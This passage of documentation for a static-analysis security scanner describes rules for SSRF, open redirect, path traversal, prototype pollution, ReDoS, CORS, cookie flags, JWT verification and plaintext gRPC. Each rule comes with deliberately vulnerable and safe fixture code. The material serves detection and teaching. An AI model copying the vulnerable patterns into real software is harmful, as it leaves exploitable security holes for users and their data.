import axios from "axios";
import http from "http";

const app = express();

// Vulnerable 1: Direct req.query.url in axios.get
app.get("/proxy", async (req: Request, res: Response) => {
  const response = await axios.get(req.query.url as string);
  res.send(response.data);
});

// Vulnerable 2: fetch() with variable derived from request body
app.post("/webhook", async (req: Request, res: Response) => {
  const webhookUrl = req.body.webhookUrl;
  const result = await fetch(webhookUrl, { method: "POST" });
  res.json({ ok: result.ok });
});

// Vulnerable 3: http.get() with image_url from request query
app.get("/avatar", (req: Request, res: Response) => {
  const imageUrl = req.query.image_url as string;
  http.get(imageUrl, (stream) => {
    stream.pipe(res);
... (truncated; see src/lib/rules/fixtures/ssrf-javascript.vulnerable.ts)
```

**Safe example** ([`src/lib/rules/fixtures/ssrf-javascript.safe.ts`](../src/lib/rules/fixtures/ssrf-javascript.safe.ts)):

```ts
import express, { Request, Response } from "express";
import axios from "axios";
import http from "http";
import { isPrivateIPv4 } from "@/lib/queue/outbound-dispatch";

const app = express();

const ALLOWED_DOMAINS = ["api.example.com", "hooks.slack.com"];

function isAllowedHost(url: string): boolean {
  try {
    const parsed = new URL(url);
    return ALLOWED_DOMAINS.includes(parsed.hostname);
  } catch {
    return false;
  }
}

// Safe 1: Constant literal URL in fetch
app.get("/health", async (_req: Request, res: Response) => {
  const result = await fetch("https://api.github.com/zen");
  res.send(await result.text());
});

... (truncated; see src/lib/rules/fixtures/ssrf-javascript.safe.ts)
```

### SEC_OPEN_REDIRECT

**Unvalidated Open Redirect**

Flags HTTP redirect responses whose target URL is derived from unvalidated query/body parameters without host or route allowlist validation.

- **CWE:** `CWE-601`
- **Severity:** `MEDIUM`
- **Languages:** JavaScript, TypeScript (Express), Python (Flask, Django, FastAPI)
- **Disable:** `disabledRules: ["SEC_OPEN_REDIRECT"]` (family flag: `openRedirectRulesEnabled: false`)

**Vulnerable example** ([`src/lib/rules/fixtures/open-redirect-express.vulnerable.ts`](../src/lib/rules/fixtures/open-redirect-express.vulnerable.ts)):

```ts
import express, { type Request, type Response } from "express";

const app = express();

// Vulnerable 1: Direct req.query.next redirect in Express
app.get("/login", (req: Request, res: Response) => {
  res.redirect(req.query.next as string);
});

// Vulnerable 2: Intermediate returnUrl variable without validation
app.get("/logout", (req: Request, res: Response) => {
  const returnUrl = req.query.returnUrl as string;
  res.redirect(returnUrl);
});

// Vulnerable 3: Response.redirect with request parameter
export async function handleRedirect(req: Request) {
  const target = req.query.redirect as string;
  return Response.redirect(target);
}
```

**Safe example** ([`src/lib/rules/fixtures/open-redirect-express.safe.ts`](../src/lib/rules/fixtures/open-redirect-express.safe.ts)):

```ts
import express, { Request, Response } from "express";

const app = express();

const ALLOWED_DOMAINS = ["example.com", "app.example.com"];

function isValidRedirect(url: string): boolean {
  try {
    const parsed = new URL(url, "https://example.com");
    return ALLOWED_DOMAINS.includes(parsed.hostname);
  } catch {
    return false;
  }
}

// Safe 1: Constant literal redirect
app.get("/home", (_req: Request, res: Response) => {
  res.redirect("/dashboard");
});

// Safe 2: Constant status code and literal URL
app.get("/old-portal", (_req: Request, res: Response) => {
  res.redirect(301, "/new-portal");
});
... (truncated; see src/lib/rules/fixtures/open-redirect-express.safe.ts)
```

### SEC_PATH_TRAVERSAL

**Path Traversal in Filesystem Sinks**

Detects file reads, writes, or downloads passing user-controlled paths without canonicalization and root-directory prefix containment checks.

- **CWE:** `CWE-22`
- **Severity:** `HIGH`
- **Languages:** JavaScript, TypeScript (Node.js), Python
- **Disable:** `disabledRules: ["SEC_PATH_TRAVERSAL"]` (family flag: `pathTraversalRulesEnabled: false`)

**Vulnerable example** ([`src/lib/rules/fixtures/path-traversal-node.vulnerable.ts`](../src/lib/rules/fixtures/path-traversal-node.vulnerable.ts)):

```ts
import fs from "node:fs";
import path from "node:path";

declare const AdmZip: new (filePath: string) => {
  extractAllTo: (targetPath: string, overwrite?: boolean) => void;
};
declare const unzipper: {
  Extract: (opts: { path: string }) => NodeJS.WritableStream;
};
declare const tar: {
  extract: (opts: { file: string; cwd: string }) => Promise<void>;
};

const UPLOAD_DIR = "/var/app/uploads";

interface RequestLike {
  query: Record<string, string | undefined>;
  params: Record<string, string | undefined>;
  file?: { path: string };
}

interface ResponseLike {
  sendFile: (p: string) => void;
}
... (truncated; see src/lib/rules/fixtures/path-traversal-node.vulnerable.ts)
```

**Safe example** ([`src/lib/rules/fixtures/path-traversal-node.safe.ts`](../src/lib/rules/fixtures/path-traversal-node.safe.ts)):

```ts
import fs from "node:fs";
import path from "node:path";

declare const AdmZip: new (filePath: string) => {
  extractAllTo: (targetPath: string, overwrite?: boolean) => void;
};
declare const tar: {
  extract: (opts: {
    file: string;
    cwd: string;
    filter?: (entry: string) => boolean;
  }) => Promise<void>;
};

const BASE_DIR = "/var/app/uploads";
const DEFAULT_SCHEMA_PATH = "/etc/app/schema.json";

interface RequestLike {
  query: Record<string, string | undefined>;
  params: Record<string, string | undefined>;
}

interface ResponseLike {
  sendFile: (p: string) => void;
... (truncated; see src/lib/rules/fixtures/path-traversal-node.safe.ts)
```

### SEC_ZIP_SLIP

**Zip Slip / Unsafe Archive Extraction**

Flags archive extraction calls (adm-zip, tar, zipfile, tarfile.extractall) that extract entries without validating destination path containment.

- **CWE:** `CWE-22`
- **Severity:** `HIGH`
- **Languages:** JavaScript, TypeScript (Node.js), Python
- **Disable:** `disabledRules: ["SEC_ZIP_SLIP"]` (family flag: `pathTraversalRulesEnabled: false`)

**Vulnerable example** ([`src/lib/rules/fixtures/path-traversal-python.vulnerable.py`](../src/lib/rules/fixtures/path-traversal-python.vulnerable.py)):

```python
import os
import tarfile
import zipfile
from pathlib import Path
from flask import request, send_file

UPLOAD_DIR = "/var/app/uploads"


def read_user_file():
    filename = request.args.get("file", "")
    return open(os.path.join(UPLOAD_DIR, filename), "r").read()


def download_report(filename: str):
    report_path = os.path.join(UPLOAD_DIR, filename)
    return send_file(report_path)


def read_doc_via_pathlib():
    doc = request.args.get("doc", "")
    return Path(doc).read_text()


... (truncated; see src/lib/rules/fixtures/path-traversal-python.vulnerable.py)
```

**Safe example** ([`src/lib/rules/fixtures/path-traversal-python.safe.py`](../src/lib/rules/fixtures/path-traversal-python.safe.py)):

```python
import os
import tarfile
import zipfile
from flask import request, send_file

UPLOAD_DIR = "/var/app/uploads"
DEFAULT_CONFIG_PATH = "/etc/app/config.json"


def read_constant_config():
    with open(DEFAULT_CONFIG_PATH, "r") as fh:
        return fh.read()


def read_validated_user_file():
    base_dir = os.path.realpath(UPLOAD_DIR)
    requested = request.args.get("file", "")
    resolved = os.path.realpath(os.path.join(base_dir, requested))
    if os.path.commonpath([base_dir, resolved]) != base_dir:
        raise ValueError("Invalid file path")
    with open(resolved, "r") as fh:
        return fh.read()


... (truncated; see src/lib/rules/fixtures/path-traversal-python.safe.py)
```

### SEC_JS_PROTOTYPE_POLLUTION_DIRECT

**Direct Prototype Property Mutation**

Detects direct assignments to **proto**, constructor.prototype, or Object.prototype bracket keys.

- **CWE:** `CWE-1321`
- **Severity:** `HIGH`
- **Languages:** JavaScript, TypeScript
- **Disable:** `disabledRules: ["SEC_JS_PROTOTYPE_POLLUTION_DIRECT"]` (family flag: `patternRulesEnabled: false`)

**Vulnerable example** ([`src/lib/rules/prototype-pollution-rules.test.ts`](../src/lib/rules/prototype-pollution-rules.test.ts)):

```ts
obj["__proto__"]["isAdmin"] = true;
```

**Safe example** ([`src/lib/rules/prototype-pollution-rules.test.ts`](../src/lib/rules/prototype-pollution-rules.test.ts)):

```ts
const store = new Map<string, boolean>();
store.set("isAdmin", true);
```

### SEC_JS_PROTOTYPE_POLLUTION_DYNAMIC_ASSIGN

**Unguarded Dynamic Object Merge**

Detects unguarded dynamic key copy (target[key] = source[key]) without Object.hasOwn or **proto** key filtering.

- **CWE:** `CWE-1321`
- **Severity:** `HIGH`
- **Languages:** JavaScript, TypeScript
- **Disable:** `disabledRules: ["SEC_JS_PROTOTYPE_POLLUTION_DYNAMIC_ASSIGN"]` (family flag: `patternRulesEnabled: false`)

**Vulnerable example** ([`src/lib/rules/prototype-pollution-rules.test.ts`](../src/lib/rules/prototype-pollution-rules.test.ts)):

```ts
for (const key in input) {
  target[key] = input[key];
}
```

**Safe example** ([`src/lib/rules/prototype-pollution-rules.test.ts`](../src/lib/rules/prototype-pollution-rules.test.ts)):

```ts
for (const key of Object.keys(input)) {
  if (key === "__proto__" || !Object.hasOwn(input, key)) continue;
  target[key] = input[key];
}
```

### SEC_JS_PROTOTYPE_POLLUTION_OBJECT_ASSIGN

**Unsafe Object.assign From Request Input**

Flags Object.assign() calls directly merging req.body, req.query, or unvalidated user objects into shared targets.

- **CWE:** `CWE-1321`
- **Severity:** `MEDIUM`
- **Languages:** JavaScript, TypeScript
- **Disable:** `disabledRules: ["SEC_JS_PROTOTYPE_POLLUTION_OBJECT_ASSIGN"]` (family flag: `patternRulesEnabled: false`)

**Vulnerable example** ([`src/lib/rules/prototype-pollution-rules.test.ts`](../src/lib/rules/prototype-pollution-rules.test.ts)):

```ts
Object.assign(settings, req.body);
```

**Safe example** ([`src/lib/rules/prototype-pollution-rules.test.ts`](../src/lib/rules/prototype-pollution-rules.test.ts)):

```ts
const { theme, timezone } = settingsSchema.parse(req.body);
Object.assign(settings, { theme, timezone });
```

### SEC_REDOS

**Catastrophic Backtracking Regular Expression (ReDoS)**

Detects nested quantifiers and ambiguous alternation inside regular expression literals, RegExp constructors, and re.compile calls.

- **CWE:** `CWE-1333`
- **Severity:** `HIGH`
- **Languages:** JavaScript, TypeScript, Python
- **Disable:** `disabledRules: ["SEC_REDOS"]` (family flag: `redosRulesEnabled: false`)

**Vulnerable example** ([`src/lib/rules/fixtures/redos-js.vulnerable.ts`](../src/lib/rules/fixtures/redos-js.vulnerable.ts)):

```ts
export const EMAIL_EVIL_REGEX = /^([a-zA-Z0-9]+)+@example\.com$/;

export const NESTED_WORD_RE = new RegExp("(\\w+)*$");

export const OVERLAP_ALT_RE = /^(a|ab)+$/;

export const ADJACENT_WILDCARD_RE = /^prefix.*.*suffix$/;
```

**Safe example** ([`src/lib/rules/fixtures/redos-js.safe.ts`](../src/lib/rules/fixtures/redos-js.safe.ts)):

```ts
export const SAFE_EMAIL_REGEX = /^[a-zA-Z0-9._%+-]+@[a-zA-Z0-9.-]+\.[a-zA-Z]{2,}$/;

export const SAFE_DOMAIN_REGEX = /^(?:[a-z0-9-]+\.)+[a-z]{2,}$/;

export const SAFE_DATE_REGEX = new RegExp("^\\d{4}-\\d{2}-\\d{2}$");

export const SAFE_PROTOCOL_REGEX = /(http|https):\/\/[a-z0-9.-]+/;

export function computeRatio(a: number, b: number, c: number) {
  return a / b / c;
}
```

## Authentication, CORS & Cookies

### SEC_CORS_WILDCARD_CREDENTIALS

**Wildcard CORS Origin With Credentials**

Flags CORS middleware combining wildcard/permissive origin ('*' or true) with credentials: true / supports_credentials=True.

- **CWE:** `CWE-942`
- **Severity:** `HIGH`
- **Languages:** JavaScript, TypeScript (Express), Python (Flask, Django, FastAPI)
- **Disable:** `disabledRules: ["SEC_CORS_WILDCARD_CREDENTIALS"]` (family flag: `corsCookieRulesEnabled: false`)

**Vulnerable example** ([`src/lib/rules/fixtures/cors-cookie-express.vulnerable.ts`](../src/lib/rules/fixtures/cors-cookie-express.vulnerable.ts)):

```ts
import express, { type Request, type Response } from "express";
import cors from "cors";
import session from "express-session";

const app = express();

// Vulnerable 1: Wildcard CORS with credentials
app.use(
  cors({
    origin: "*",
    credentials: true,
  }),
);

// Vulnerable 2: Origin reflection without allowlist
app.use((req: Request, res: Response, next) => {
  res.setHeader("Access-Control-Allow-Origin", req.headers.origin as string);
  res.setHeader("Access-Control-Allow-Credentials", "true");
  next();
});

// Vulnerable 3: Cookie without httpOnly, secure, or sameSite
app.post("/login", (req: Request, res: Response) => {
  res.cookie("auth_token", "secret_val");
... (truncated; see src/lib/rules/fixtures/cors-cookie-express.vulnerable.ts)
```

**Safe example** ([`src/lib/rules/fixtures/cors-cookie-express.safe.ts`](../src/lib/rules/fixtures/cors-cookie-express.safe.ts)):

```ts
import express, { type Request, type Response } from "express";
import cors from "cors";
import session from "express-session";

const app = express();

const ALLOWED_ORIGINS = ["https://app.example.com", "https://admin.example.com"];

// Safe 1: Explicit origin allowlist with credentials
app.use(
  cors({
    origin: ALLOWED_ORIGINS,
    credentials: true,
  }),
);

// Safe 2: Validated origin reflection
app.use((req: Request, res: Response, next) => {
  const origin = req.headers.origin;
  if (origin && ALLOWED_ORIGINS.includes(origin)) {
    res.setHeader("Access-Control-Allow-Origin", origin);
    res.setHeader("Access-Control-Allow-Credentials", "true");
  }
  next();
... (truncated; see src/lib/rules/fixtures/cors-cookie-express.safe.ts)
```

### SEC_CORS_ORIGIN_REFLECTION

**Unvalidated CORS Origin Reflection**

Detects Access-Control-Allow-Origin headers or CORS origin callbacks that dynamically reflect incoming Origin headers without an allowlist check.

- **CWE:** `CWE-942`
- **Severity:** `HIGH`
- **Languages:** JavaScript, TypeScript (Express), Python (Flask, Django, FastAPI)
- **Disable:** `disabledRules: ["SEC_CORS_ORIGIN_REFLECTION"]` (family flag: `corsCookieRulesEnabled: false`)

**Vulnerable example** ([`src/lib/rules/fixtures/cors-cookie-flask.vulnerable.py`](../src/lib/rules/fixtures/cors-cookie-flask.vulnerable.py)):

```python
from flask import Flask, request, make_response
from flask_cors import CORS

app = Flask(__name__)

# Vulnerable 1: Wildcard CORS with credentials
CORS(app, origins="*", supports_credentials=True)

# Vulnerable 2: Origin reflection without allowlist
@app.after_request
def add_cors_headers(response):
    response.headers["Access-Control-Allow-Origin"] = request.headers.get("Origin")
    response.headers["Access-Control-Allow-Credentials"] = "true"
    return response

# Vulnerable 3: Cookie set without security flags
@app.route("/login", methods=["POST"])
def login():
    resp = make_response({"status": "ok"})
    resp.set_cookie("auth_token", "secret123")
    return resp

# Vulnerable 4: Insecure session cookie settings
app.config["SESSION_COOKIE_HTTPONLY"] = False
... (truncated; see src/lib/rules/fixtures/cors-cookie-flask.vulnerable.py)
```

**Safe example** ([`src/lib/rules/fixtures/cors-cookie-flask.safe.py`](../src/lib/rules/fixtures/cors-cookie-flask.safe.py)):

```python
from flask import Flask, request, make_response
from flask_cors import CORS

app = Flask(__name__)

ALLOWED_ORIGINS = ["https://app.example.com", "https://api.example.com"]

# Safe 1: Explicit origin allowlist with credentials
CORS(app, origins=ALLOWED_ORIGINS, supports_credentials=True)

# Safe 2: Validated origin reflection
@app.after_request
def add_cors_headers(response):
    origin = request.headers.get("Origin")
    if origin and origin in ALLOWED_ORIGINS:
        response.headers["Access-Control-Allow-Origin"] = origin
        response.headers["Access-Control-Allow-Credentials"] = "true"
    return response

# Safe 3: Cookie configured with all security parameters
@app.route("/login", methods=["POST"])
def login():
    resp = make_response({"status": "ok"})
    resp.set_cookie("auth_token", "secret123", httponly=True, secure=True, samesite="Strict")
... (truncated; see src/lib/rules/fixtures/cors-cookie-flask.safe.py)
```

### SEC_COOKIE_MISSING_HTTPONLY

**Session Cookie Missing HttpOnly Flag**

Detects session/auth cookies explicitly setting httpOnly: false or omitting HttpOnly protection, exposing tokens to XSS reads.

- **CWE:** `CWE-1004`
- **Severity:** `MEDIUM`
- **Languages:** JavaScript, TypeScript (Express), Python (Flask, Django, FastAPI)
- **Disable:** `disabledRules: ["SEC_COOKIE_MISSING_HTTPONLY"]` (family flag: `corsCookieRulesEnabled: false`)

**Vulnerable example** ([`src/lib/rules/fixtures/cors-cookie-fastapi.vulnerable.py`](../src/lib/rules/fixtures/cors-cookie-fastapi.vulnerable.py)):

```python
from fastapi import FastAPI, Response
from fastapi.middleware.cors import CORSMiddleware

app = FastAPI()

# Vulnerable 1: CORSMiddleware with wildcard origins and credentials
app.add_middleware(
    CORSMiddleware,
    allow_origins=["*"],
    allow_credentials=True,
    allow_methods=["*"],
    allow_headers=["*"],
)

# Vulnerable 2: Cookie set without security attributes
@app.post("/login")
def login(response: Response):
    response.set_cookie(key="session_token", value="super_secret")
    return {"status": "ok"}
```

**Safe example** ([`src/lib/rules/fixtures/cors-cookie-fastapi.safe.py`](../src/lib/rules/fixtures/cors-cookie-fastapi.safe.py)):

```python
from fastapi import FastAPI, Response
from fastapi.middleware.cors import CORSMiddleware

app = FastAPI()

ALLOWED_ORIGINS = ["https://app.example.com", "https://api.example.com"]

# Safe 1: CORSMiddleware with explicit origin allowlist
app.add_middleware(
    CORSMiddleware,
    allow_origins=ALLOWED_ORIGINS,
    allow_credentials=True,
    allow_methods=["*"],
    allow_headers=["*"],
)

# Safe 2: Cookie set with httponly, secure, and samesite
@app.post("/login")
def login(response: Response):
    response.set_cookie(
        key="session_token",
        value="super_secret",
        httponly=True,
        secure=True,
... (truncated; see src/lib/rules/fixtures/cors-cookie-fastapi.safe.py)
```

### SEC_COOKIE_MISSING_SECURE

**Session Cookie Missing Secure Flag**

Flags cookies or Django SESSION_COOKIE_SECURE/CSRF_COOKIE_SECURE settings configured with secure: false or omitting TLS transport protection.

- **CWE:** `CWE-614`
- **Severity:** `HIGH`
- **Languages:** JavaScript, TypeScript (Express), Python (Flask, Django, FastAPI)
- **Disable:** `disabledRules: ["SEC_COOKIE_MISSING_SECURE"]` (family flag: `corsCookieRulesEnabled: false`)

**Vulnerable example** ([`src/lib/rules/fixtures/cors-cookie-django.vulnerable.py`](../src/lib/rules/fixtures/cors-cookie-django.vulnerable.py)):

```python
# Django settings with vulnerable CORS and cookie configurations

# Vulnerable 1: Wildcard CORS with credentials
CORS_ALLOW_ALL_ORIGINS = True
CORS_ALLOW_CREDENTIALS = True

# Vulnerable 2: Session and CSRF cookie flags disabled
SESSION_COOKIE_HTTPONLY = False
SESSION_COOKIE_SECURE = False
SESSION_COOKIE_SAMESITE = None
CSRF_COOKIE_SECURE = False

# Vulnerable 3: Setting raw cookie without flags in view
def login_view(request):
    from django.http import HttpResponse
    response = HttpResponse("Logged in")
    response.set_cookie("auth_token", "abc123token")
    return response
```

**Safe example** ([`src/lib/rules/fixtures/cors-cookie-django.safe.py`](../src/lib/rules/fixtures/cors-cookie-django.safe.py)):

```python
# Django settings with secure CORS and cookie configurations

# Safe 1: Explicit origin allowlist with credentials
CORS_ALLOWED_ORIGINS = [
    "https://app.example.com",
    "https://admin.example.com",
]
CORS_ALLOW_CREDENTIALS = True

# Safe 2: Session and CSRF cookies properly secured
SESSION_COOKIE_HTTPONLY = True
SESSION_COOKIE_SECURE = True
SESSION_COOKIE_SAMESITE = "Lax"
CSRF_COOKIE_SECURE = True

# Safe 3: Setting cookie with all security flags in view
def login_view(request):
    from django.http import HttpResponse
    response = HttpResponse("Logged in")
    response.set_cookie("auth_token", "abc123token", httponly=True, secure=True, samesite="Lax")
    return response
```

### SEC_COOKIE_MISSING_SAMESITE

**Session Cookie Weak or Missing SameSite Attribute**

Flags session cookies omitting SameSite or using SameSite=None without strict CSRF/Secure hardening.

- **CWE:** `CWE-1275`
- **Severity:** `MEDIUM`
- **Languages:** JavaScript, TypeScript (Express), Python (Flask, Django, FastAPI)
- **Disable:** `disabledRules: ["SEC_COOKIE_MISSING_SAMESITE"]` (family flag: `corsCookieRulesEnabled: false`)

**Vulnerable example** ([`src/lib/rules/fixtures/cors-cookie-dev.vulnerable.ts`](../src/lib/rules/fixtures/cors-cookie-dev.vulnerable.ts)):

```ts
import express, { Request, Response } from "express";
import cors from "cors";

const app = express();

// In development, wildcard origin with credentials is used for testing
if (process.env.NODE_ENV !== "production") {
  app.use(
    cors({
      origin: "*",
      credentials: true,
    }),
  );

  app.post("/dev-login", (req: Request, res: Response) => {
    // In dev mode, cookies omit secure flag because HTTP is used locally
    res.cookie("dev_token", "dev_secret");
    res.send({ status: "dev_logged_in" });
  });
}
```

**Safe example** ([`src/lib/rules/fixtures/cors-cookie-express.safe.ts`](../src/lib/rules/fixtures/cors-cookie-express.safe.ts)):

```ts
import express, { type Request, type Response } from "express";
import cors from "cors";
import session from "express-session";

const app = express();

const ALLOWED_ORIGINS = ["https://app.example.com", "https://admin.example.com"];

// Safe 1: Explicit origin allowlist with credentials
app.use(
  cors({
    origin: ALLOWED_ORIGINS,
    credentials: true,
  }),
);

// Safe 2: Validated origin reflection
app.use((req: Request, res: Response, next) => {
  const origin = req.headers.origin;
  if (origin && ALLOWED_ORIGINS.includes(origin)) {
    res.setHeader("Access-Control-Allow-Origin", origin);
    res.setHeader("Access-Control-Allow-Credentials", "true");
  }
  next();
... (truncated; see src/lib/rules/fixtures/cors-cookie-express.safe.ts)
```

### SEC_JWT_MISSING_VERIFICATION

**JWT Decoded Without Signature Verification**

Detects jwt.decode() usage or jwt.verify/decode calls with verify_signature=False or ignoreExpiration=True.

- **CWE:** `CWE-347`
- **Severity:** `CRITICAL`
- **Languages:** JavaScript, TypeScript (jsonwebtoken), Python (PyJWT)
- **Disable:** `disabledRules: ["SEC_JWT_MISSING_VERIFICATION"]` (family flag: `jwtRulesEnabled: false`)

**Vulnerable example** ([`src/lib/rules/fixtures/jwt-jsonwebtoken.vulnerable.ts`](../src/lib/rules/fixtures/jwt-jsonwebtoken.vulnerable.ts)):

```ts
declare const jwt: {
  decode: (token: string, options?: Record<string, unknown>) => unknown;
  verify: (token: string, secret: string, options?: Record<string, unknown>) => unknown;
  sign: (
    payload: Record<string, unknown>,
    secret: string,
    options?: Record<string, unknown>,
  ) => string;
};

export function decodeWithoutVerify(token: string) {
  return jwt.decode(token);
}

export function verifyIgnoringExpiration(token: string) {
  return jwt.verify(token, process.env.JWT_SECRET!, {
    algorithms: ["HS256"],
    ignoreExpiration: true,
  });
}

export function verifyAllowingNoneAlg(token: string) {
  return jwt.verify(token, process.env.JWT_SECRET!, {
    algorithms: ["HS256", "none"],
... (truncated; see src/lib/rules/fixtures/jwt-jsonwebtoken.vulnerable.ts)
```

**Safe example** ([`src/lib/rules/fixtures/jwt-jsonwebtoken.safe.ts`](../src/lib/rules/fixtures/jwt-jsonwebtoken.safe.ts)):

```ts
declare const jwt: {
  decode: (token: string, options?: Record<string, unknown>) => unknown;
  verify: (token: string, secret: string, options?: Record<string, unknown>) => unknown;
  sign: (
    payload: Record<string, unknown>,
    secret: string,
    options?: Record<string, unknown>,
  ) => string;
};

export function verifyAccessToken(token: string) {
  return jwt.verify(token, process.env.JWT_SECRET!, {
    algorithms: ["HS256"],
  });
}

export function signShortLivedAccessToken(userId: string) {
  return jwt.sign({ sub: userId }, process.env.JWT_SECRET!, {
    algorithm: "HS256",
    expiresIn: "15m",
  });
}

export function signWithExplicitExpClaim(userId: string) {
... (truncated; see src/lib/rules/fixtures/jwt-jsonwebtoken.safe.ts)
```

### SEC_JWT_NONE_ALGORITHM

**JWT Allows Unsigned 'none' Algorithm**

Blocks JWT verification or signing calls permitting algorithm 'none' (algorithm downgrade / signature bypass).

- **CWE:** `CWE-327`
- **Severity:** `CRITICAL`
- **Languages:** JavaScript, TypeScript (jsonwebtoken), Python (PyJWT)
- **Disable:** `disabledRules: ["SEC_JWT_NONE_ALGORITHM"]` (family flag: `jwtRulesEnabled: false`)

**Vulnerable example** ([`src/lib/rules/fixtures/jwt-pyjwt.vulnerable.py`](../src/lib/rules/fixtures/jwt-pyjwt.vulnerable.py)):

```python
import datetime
import os
import jwt


def decode_unverified_flag(token: str):
    return jwt.decode(token, verify=False)


def decode_unverified_option(token: str):
    return jwt.decode(
        token,
        os.environ["JWT_SECRET"],
        algorithms=["HS256"],
        options={"verify_signature": False},
    )


def decode_ignore_exp(token: str):
    return jwt.decode(
        token,
        os.environ["JWT_SECRET"],
        algorithms=["HS256"],
        options={"verify_exp": False},
... (truncated; see src/lib/rules/fixtures/jwt-pyjwt.vulnerable.py)
```

**Safe example** ([`src/lib/rules/fixtures/jwt-pyjwt.safe.py`](../src/lib/rules/fixtures/jwt-pyjwt.safe.py)):

```python
import datetime
import os
import jwt


def verify_token(token: str):
    secret = os.environ["JWT_SECRET"]
    return jwt.decode(token, secret, algorithms=["HS256"])


def issue_short_lived_token(user_id: str):
    secret = os.environ["JWT_SECRET"]
    payload = {
        "sub": user_id,
        "exp": datetime.datetime.now(datetime.timezone.utc) + datetime.timedelta(minutes=15),
    }
    return jwt.encode(payload, secret, algorithm="HS256")
```

### SEC_JWT_WEAK_LITERAL_SECRET

**JWT Signed With Hardcoded Literal Secret**

Flags jwt.sign/encode/verify calls passing hardcoded string literal secrets instead of environment or KMS keys.

- **CWE:** `CWE-798`
- **Severity:** `CRITICAL`
- **Languages:** JavaScript, TypeScript (jsonwebtoken), Python (PyJWT)
- **Disable:** `disabledRules: ["SEC_JWT_WEAK_LITERAL_SECRET"]` (family flag: `jwtRulesEnabled: false`)

**Vulnerable example** ([`src/lib/rules/fixtures/jwt-jsonwebtoken.vulnerable.ts`](../src/lib/rules/fixtures/jwt-jsonwebtoken.vulnerable.ts)):

```ts
declare const jwt: {
  decode: (token: string, options?: Record<string, unknown>) => unknown;
  verify: (token: string, secret: string, options?: Record<string, unknown>) => unknown;
  sign: (
    payload: Record<string, unknown>,
    secret: string,
    options?: Record<string, unknown>,
  ) => string;
};

export function decodeWithoutVerify(token: string) {
  return jwt.decode(token);
}

export function verifyIgnoringExpiration(token: string) {
  return jwt.verify(token, process.env.JWT_SECRET!, {
    algorithms: ["HS256"],
    ignoreExpiration: true,
  });
}

export function verifyAllowingNoneAlg(token: string) {
  return jwt.verify(token, process.env.JWT_SECRET!, {
    algorithms: ["HS256", "none"],
... (truncated; see src/lib/rules/fixtures/jwt-jsonwebtoken.vulnerable.ts)
```

**Safe example** ([`src/lib/rules/fixtures/jwt-jsonwebtoken.safe.ts`](../src/lib/rules/fixtures/jwt-jsonwebtoken.safe.ts)):

```ts
declare const jwt: {
  decode: (token: string, options?: Record<string, unknown>) => unknown;
  verify: (token: string, secret: string, options?: Record<string, unknown>) => unknown;
  sign: (
    payload: Record<string, unknown>,
    secret: string,
    options?: Record<string, unknown>,
  ) => string;
};

export function verifyAccessToken(token: string) {
  return jwt.verify(token, process.env.JWT_SECRET!, {
    algorithms: ["HS256"],
  });
}

export function signShortLivedAccessToken(userId: string) {
  return jwt.sign({ sub: userId }, process.env.JWT_SECRET!, {
    algorithm: "HS256",
    expiresIn: "15m",
  });
}

export function signWithExplicitExpClaim(userId: string) {
... (truncated; see src/lib/rules/fixtures/jwt-jsonwebtoken.safe.ts)
```

### SEC_JWT_EXCESSIVE_EXPIRY

**JWT Missing or Excessive Expiration Lifetime**

Detects jwt.sign/encode tokens issued without an expiration or with lifetimes exceeding jwtMaxExpirySeconds.

- **CWE:** `CWE-613`
- **Severity:** `HIGH`
- **Languages:** JavaScript, TypeScript (jsonwebtoken), Python (PyJWT)
- **Disable:** `disabledRules: ["SEC_JWT_EXCESSIVE_EXPIRY"]` (family flag: `jwtRulesEnabled: false`)

**Vulnerable example** ([`src/lib/rules/fixtures/jwt-jsonwebtoken.vulnerable.ts`](../src/lib/rules/fixtures/jwt-jsonwebtoken.vulnerable.ts)):

```ts
declare const jwt: {
  decode: (token: string, options?: Record<string, unknown>) => unknown;
  verify: (token: string, secret: string, options?: Record<string, unknown>) => unknown;
  sign: (
    payload: Record<string, unknown>,
    secret: string,
    options?: Record<string, unknown>,
  ) => string;
};

export function decodeWithoutVerify(token: string) {
  return jwt.decode(token);
}

export function verifyIgnoringExpiration(token: string) {
  return jwt.verify(token, process.env.JWT_SECRET!, {
    algorithms: ["HS256"],
    ignoreExpiration: true,
  });
}

export function verifyAllowingNoneAlg(token: string) {
  return jwt.verify(token, process.env.JWT_SECRET!, {
    algorithms: ["HS256", "none"],
... (truncated; see src/lib/rules/fixtures/jwt-jsonwebtoken.vulnerable.ts)
```

**Safe example** ([`src/lib/rules/fixtures/jwt-jsonwebtoken.safe.ts`](../src/lib/rules/fixtures/jwt-jsonwebtoken.safe.ts)):

```ts
declare const jwt: {
  decode: (token: string, options?: Record<string, unknown>) => unknown;
  verify: (token: string, secret: string, options?: Record<string, unknown>) => unknown;
  sign: (
    payload: Record<string, unknown>,
    secret: string,
    options?: Record<string, unknown>,
  ) => string;
};

export function verifyAccessToken(token: string) {
  return jwt.verify(token, process.env.JWT_SECRET!, {
    algorithms: ["HS256"],
  });
}

export function signShortLivedAccessToken(userId: string) {
  return jwt.sign({ sub: userId }, process.env.JWT_SECRET!, {
    algorithm: "HS256",
    expiresIn: "15m",
  });
}

export function signWithExplicitExpClaim(userId: string) {
... (truncated; see src/lib/rules/fixtures/jwt-jsonwebtoken.safe.ts)
```

### SEC_GRPC_PLAINTEXT_CHANNEL

**Plaintext gRPC Client Channel**

Flags unencrypted gRPC channels (`grpc.insecure_channel`, `grpc.aio.insecure_channel`, `grpc.WithInsecure`, `insecure.NewCredentials`, `grpc.Dial` / `grpc.NewClient` missing `WithTransportCredentials`, `ManagedChannelBuilder.usePlaintext()`, `InsecureChannelCredentials.create()`, `credentials.createInsecure()`). Loopback targets (`localhost`, `127.0.0.1`, `::1`, `[::1]`) are lowered to LOW severity by default or skipped via `rules.grpc.loopbackBehavior`.

- **CWE:** `CWE-319`
- **Severity:** `HIGH`
- **Languages:** Python (grpc / grpcio / grpc.aio), Go (google.golang.org/grpc), Java (io.grpc ManagedChannelBuilder / NettyChannelBuilder / Grpc), Node.js / TypeScript (@grpc/grpc-js / grpc)
- **Disable:** `disabledRules: ["SEC_GRPC_PLAINTEXT_CHANNEL"]` (family flag: `grpcRulesEnabled: false`)

**Vulnerable example** ([`src/lib/rules/fixtures/grpc-go.vulnerable.go`](../src/lib/rules/fixtures/grpc-go.vulnerable.go)):

```go
package grpcservice

import "google.golang.org/grpc"

func dialOrders() (*grpc.ClientConn, error) {
	return grpc.Dial("orders.internal:50051", grpc.WithInsecure())
}

func newOrdersServer() *grpc.Server {
	return grpc.NewServer()
}
```

